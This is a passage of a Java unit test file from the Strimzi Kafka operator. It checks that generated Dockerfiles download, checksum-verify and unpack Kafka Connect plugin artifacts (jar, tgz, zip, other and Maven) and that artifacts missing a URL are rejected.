/*
 * Copyright Strimzi authors.
 * License: Apache License 2.0 (see the file LICENSE or http://apache.org/licenses/LICENSE-2.0.html).
 */
package io.strimzi.operator.cluster.model;

import io.strimzi.api.kafka.model.connect.build.Artifact;
import io.strimzi.api.kafka.model.connect.build.Build;
import io.strimzi.api.kafka.model.connect.build.BuildBuilder;
import io.strimzi.api.kafka.model.connect.build.JarArtifact;
import io.strimzi.api.kafka.model.connect.build.JarArtifactBuilder;
import io.strimzi.api.kafka.model.connect.build.MavenArtifact;
import io.strimzi.api.kafka.model.connect.build.MavenArtifactBuilder;
import io.strimzi.api.kafka.model.connect.build.MavenArtifactIncludeScope;
import io.strimzi.api.kafka.model.connect.build.MavenMirrorBuilder;
import io.strimzi.api.kafka.model.connect.build.OtherArtifact;
import io.strimzi.api.kafka.model.connect.build.OtherArtifactBuilder;
import io.strimzi.api.kafka.model.connect.build.PluginBuilder;
import io.strimzi.api.kafka.model.connect.build.TgzArtifactBuilder;
import io.strimzi.api.kafka.model.connect.build.ZipArtifact;
import io.strimzi.api.kafka.model.connect.build.ZipArtifactBuilder;
import io.strimzi.operator.common.InvalidConfigurationException;
import org.junit.jupiter.api.Test;

import java.util.List;

import static io.strimzi.operator.cluster.TestUtils.IsEquivalent.isEquivalent;
import static java.util.Collections.emptyList;
import static java.util.Collections.singletonList;
import static org.hamcrest.CoreMatchers.is;
import static org.hamcrest.MatcherAssert.assertThat;
import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertThrows;

public class KafkaConnectDockerfileTest {
    private static final SharedEnvironmentProvider SHARED_ENV_PROVIDER = new MockSharedEnvironmentProvider();

    private final Artifact jarArtifactNoChecksum = new JarArtifactBuilder()
            .withUrl("https://mydomain.tld/my.jar")
            .build();

    private final Artifact jarArtifactWithChecksum = new JarArtifactBuilder()
            .withUrl("https://mydomain.tld/my2.jar")
            .withSha512sum("sha-512-checksum")
            .build();

    private final Artifact otherArtifactNoChecksum = new OtherArtifactBuilder()
            .withUrl("https://mydomain.tld/download?artifact=my.so")
            .withFileName("my.so")
            .build();

    private final Artifact otherArtifactWithChecksum = new OtherArtifactBuilder()
            .withUrl("https://mydomain.tld/download?artifactId=1874")
            .withSha512sum("sha-512-checksum")
            .withFileName("my2.so")
            .build();

    private final Artifact otherArtifactWithChecksumWithoutName = new OtherArtifactBuilder()
            .withUrl("https://mydomain.tld/download?artifactId=1874")
            .withSha512sum("sha-512-checksum")
            .build();

    private final Artifact tgzArtifactNoChecksum = new TgzArtifactBuilder()
            .withUrl("https://mydomain.tld/my.tgz")
            .build();

    private final Artifact zipArtifactNoChecksum = new ZipArtifactBuilder()
            .withUrl("https://mydomain.tld/my.zip")
            .build();

    private final Artifact tgzArtifactWithChecksum = new TgzArtifactBuilder()
            .withUrl("https://mydomain.tld/my2.tgz")
            .withSha512sum("sha-512-checksum")
            .build();

    private final Artifact zipArtifactWithChecksum = new ZipArtifactBuilder()
            .withUrl("https://mydomain.tld/my2.zip")
            .withSha512sum("sha-512-checksum")
            .build();

    @Test
    public void testEmptyDockerfile()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(emptyList())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM myImage:latest"));
    }

    @Test
    public void testNoArtifacts()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(emptyList())
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM myImage:latest"));
    }

    @Test
    public void testNoChecksumJarArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(jarArtifactNoChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/51e5038c' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/51e5038c/51e5038c.jar' 'https://mydomain.tld/my.jar'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testChecksumJarArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(jarArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/0df6d15c' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' 'https://mydomain.tld/my2.jar' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' > '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testNoChecksumOtherArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(otherArtifactNoChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/2c3b64c7' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/2c3b64c7/my.so' 'https://mydomain.tld/download?artifact=my.so'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testChecksumOtherArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(otherArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/2e6fee06' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/2e6fee06/my2.so' 'https://mydomain.tld/download?artifactId=1874' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/2e6fee06/my2.so' > '/tmp/artifacts/my-connector-plugin/2e6fee06/my2.so.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/2e6fee06/my2.so.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/2e6fee06/my2.so.sha512'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testChecksumOtherArtifactWithoutName()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(otherArtifactWithChecksumWithoutName)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/2e6fee06' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/2e6fee06/2e6fee06' 'https://mydomain.tld/download?artifactId=1874' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/2e6fee06/2e6fee06' > '/tmp/artifacts/my-connector-plugin/2e6fee06/2e6fee06.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/2e6fee06/2e6fee06.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/2e6fee06/2e6fee06.sha512'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testMultipleJarArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(jarArtifactNoChecksum, jarArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/51e5038c' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/51e5038c/51e5038c.jar' 'https://mydomain.tld/my.jar'",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/0df6d15c' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' 'https://mydomain.tld/my2.jar' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' > '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testNoChecksumTgzArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(tgzArtifactNoChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/6718766b' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/6718766b.tgz' 'https://mydomain.tld/my.tgz' \\",
                "      && 'tar' 'xvfz' '/tmp/artifacts/my-connector-plugin/6718766b.tgz' '-C' '/tmp/artifacts/my-connector-plugin/6718766b' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/6718766b.tgz'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testNoChecksumZipArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(zipArtifactNoChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/d8d533bc' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip' 'https://mydomain.tld/my.zip' \\",
                "      && 'unzip' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip' '-d' '/tmp/artifacts/my-connector-plugin/d8d533bc' \\",
                "      && 'find' '/tmp/artifacts/my-connector-plugin/d8d533bc' '-type' 'l' | 'xargs' 'rm' '-f' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testChecksumZipArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(zipArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/90e04094.zip' 'https://mydomain.tld/my2.zip' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/90e04094.zip' > '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'unzip' '/tmp/artifacts/my-connector-plugin/90e04094.zip' '-d' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'find' '/tmp/artifacts/my-connector-plugin/90e04094' '-type' 'l' | 'xargs' 'rm' '-f' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/90e04094.zip'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testChecksumTgzArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(tgzArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/638bd501' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/638bd501.tgz' 'https://mydomain.tld/my2.tgz' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/638bd501.tgz' > '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'tar' 'xvfz' '/tmp/artifacts/my-connector-plugin/638bd501.tgz' '-C' '/tmp/artifacts/my-connector-plugin/638bd501' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/638bd501.tgz'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testMultipleTgzArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(tgzArtifactNoChecksum, tgzArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/6718766b' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/6718766b.tgz' 'https://mydomain.tld/my.tgz' \\",
                "      && 'tar' 'xvfz' '/tmp/artifacts/my-connector-plugin/6718766b.tgz' '-C' '/tmp/artifacts/my-connector-plugin/6718766b' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/6718766b.tgz'",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/638bd501' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/638bd501.tgz' 'https://mydomain.tld/my2.tgz' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/638bd501.tgz' > '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/638bd501.tgz.sha512' \\",
                "      && 'tar' 'xvfz' '/tmp/artifacts/my-connector-plugin/638bd501.tgz' '-C' '/tmp/artifacts/my-connector-plugin/638bd501' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/638bd501.tgz'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testMultipleZipArtifact()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(zipArtifactNoChecksum, zipArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/d8d533bc' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip' 'https://mydomain.tld/my.zip' \\",
                "      && 'unzip' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip' '-d' '/tmp/artifacts/my-connector-plugin/d8d533bc' \\",
                "      && 'find' '/tmp/artifacts/my-connector-plugin/d8d533bc' '-type' 'l' | 'xargs' 'rm' '-f' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/d8d533bc.zip'",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/90e04094.zip' 'https://mydomain.tld/my2.zip' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/90e04094.zip' > '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'unzip' '/tmp/artifacts/my-connector-plugin/90e04094.zip' '-d' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'find' '/tmp/artifacts/my-connector-plugin/90e04094' '-type' 'l' | 'xargs' 'rm' '-f' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/90e04094.zip'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testDockerfileWithComments()   {
        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(jarArtifactNoChecksum, jarArtifactWithChecksum)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/51e5038c' \\\n" +
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/51e5038c/51e5038c.jar' 'https://mydomain.tld/my.jar'\n" +
                "\n" +
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/0df6d15c' \\\n" +
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' 'https://mydomain.tld/my2.jar' \\\n" +
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar' > '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\\n" +
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512' \\\n" +
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/0df6d15c/0df6d15c.jar.sha512'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testNoUrlWhenRequired() {
        Artifact tgzArtifact = new TgzArtifactBuilder()
                .build();
        Artifact jarArtifact = new JarArtifactBuilder()
                .build();
        Artifact zipArtifact = new ZipArtifactBuilder()
                .build();
        Artifact otherArtifact = new OtherArtifactBuilder()
                .build();

        Build connectBuildTgz = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(tgzArtifact))
                        .build())
                .build();

        Throwable e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile("myImage:latest", connectBuildTgz, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage(), is("`tgz` artifact is missing a URL."));

        Build connectBuildZip = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(zipArtifact))
                        .build())
                .build();

        e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile("myImage:latest", connectBuildZip, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage(), is("`zip` artifact is missing a URL."));

        Build connectBuildJar = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(jarArtifact))
                        .build())
                .build();

        e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile("myImage:latest", connectBuildJar, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage(), is("`jar` artifact is missing a URL."));

        Build connectBuildOther = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(singletonList(otherArtifact))
                        .build())
                .build();

        e = assertThrows(InvalidConfigurationException.class, () -> new KafkaConnectDockerfile("myImage:latest", connectBuildOther, SHARED_ENV_PROVIDER));
        assertThat(e.getMessage(), is("`other` artifact is missing a URL."));
    }

    @Test
    public void testInsecureArtifacts()   {
        OtherArtifact art1 = new OtherArtifactBuilder((OtherArtifact) otherArtifactNoChecksum)
                .withInsecure(true)
                .build();

        ZipArtifact art2 = new ZipArtifactBuilder((ZipArtifact) zipArtifactWithChecksum)
                .withInsecure(true)
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(art1, art2)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), isEquivalent("FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'curl' '-f' '-k' '-L' '--output' '/tmp/artifacts/my-connector-plugin/90e04094.zip' 'https://mydomain.tld/my2.zip' \\",
                "      && 'echo' 'sha-512-checksum /tmp/artifacts/my-connector-plugin/90e04094.zip' > '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'sha512sum' '-c' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'rm' '-f' '/tmp/artifacts/my-connector-plugin/90e04094.zip.sha512' \\",
                "      && 'unzip' '/tmp/artifacts/my-connector-plugin/90e04094.zip' '-d' '/tmp/artifacts/my-connector-plugin/90e04094' \\",
                "      && 'find' '/tmp/artifacts/my-connector-plugin/90e04094' '-type' 'l' | 'xargs' 'rm' '-f' \\",
                "      && 'rm' '-vf' '/tmp/artifacts/my-connector-plugin/90e04094.zip'",
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/2c3b64c7' \\",
                "      && 'curl' '-f' '-k' '-L' '--output' '/tmp/artifacts/my-connector-plugin/2c3b64c7/my.so' 'https://mydomain.tld/download?artifact=my.so'",
                "FROM myImage:latest",
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/"));
    }

    @Test
    public void testMavenDockerfile()   {
        JarArtifact jar = new JarArtifactBuilder()
                .withUrl("http://url.com/ar.jar")
                .build();

        MavenArtifact mvn1 = new MavenArtifactBuilder()
                .withGroup("g1")
                .withArtifact("a1")
                .withVersion("v1")
                .build();

        MavenArtifact mvn2 = new MavenArtifactBuilder()
                .withGroup("g2")
                .withArtifact("a2")
                .withVersion("v2")
                .build();

        Build connectBuild = new BuildBuilder()
                .withPlugins(
                    new PluginBuilder()
                        .withName("my-connector-plugin")
                        .withArtifacts(jar, mvn1, mvn2)
                        .build(),
                    new PluginBuilder()
                        .withName("other-connector-plugin")
                        .withArtifacts(jar)
                        .build())
                .build();

        KafkaConnectDockerfile df = new KafkaConnectDockerfile("myImage:latest", connectBuild, SHARED_ENV_PROVIDER);

        assertThat(df.getDockerfile(), is("##############################\n" +
                "##############################\n" +
                "# This file is automatically generated by the Strimzi Cluster Operator\n" +
                "# Any changes to this file will be ignored and overwritten!\n" +
                "##############################\n" +
                "##############################\n" +
                "\n" +
                "FROM quay.io/strimzi/maven-builder:latest AS downloadArtifacts\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin my-connector-plugin\n" +
                "##########\n" +
                "RUN 'mkdir' '-p' '/tmp/artifacts/my-connector-plugin/9bb2fd11' \\\n" +
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/my-connector-plugin/9bb2fd11/9bb2fd11.jar' 'http://url.com/ar.jar'\n" +
                "\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/64cebd9c/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/64cebd9c' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/64cebd9c/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/64cebd9c/a1-v1.jar' 'https://repo1.maven.org/maven2/g1/a1/v1/a1-v1.jar'\n" +
                "\n" +
                "RUN 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/maven/my-connector-plugin/9983060e/pom.xml' 'https://repo1.maven.org/maven2/g2/a2/v2/a2-v2.pom' \\\n" +
                "      && 'echo' '<settings xmlns=\"http://maven.apache.org/SETTINGS/1.0.0\"><profiles><profile><id>download</id><repositories><repository><id>custom-repo</id><url>https://repo1.maven.org/maven2/</url></repository></repositories></profile></profiles><activeProfiles><activeProfile>download</activeProfile></activeProfiles></settings>' > '/tmp/maven/my-connector-plugin/9983060e/settings.xml' \\\n" +
                "      && 'mvn' 'dependency:copy-dependencies' '-s' '/tmp/maven/my-connector-plugin/9983060e/settings.xml' '-DoutputDirectory=/tmp/artifacts/my-connector-plugin/9983060e' '-DincludeScope=' '-f' '/tmp/maven/my-connector-plugin/9983060e/pom.xml' \\\n" +
                "      && 'curl' '-f' '-L' '--create-dirs' '--output' '/tmp/artifacts/my-connector-plugin/9983060e/a2-v2.jar' 'https://repo1.maven.org/maven2/g2/a2/v2/a2-v2.jar'\n" +
                "\n" +
                "##########\n" +
                "# Connector plugin other-connector-plugin\n" +
                "##########\n" +
                "RUN 'mkdir' '-p' '/tmp/artifacts/other-connector-plugin/9bb2fd11' \\\n" +
                "      && 'curl' '-f' '-L' '--output' '/tmp/artifacts/other-connector-plugin/9bb2fd11/9bb2fd11.jar' 'http://url.com/ar.jar'\n" +
                "\n" +
                "FROM myImage:latest\n" +
                "\n" +
                "COPY --from=downloadArtifacts /tmp/artifacts/ /opt/kafka/plugins/\n" +
                "\n"));
    }

    @Test
    public void testMavenDockerfileWithCustomRepoUrl()   {
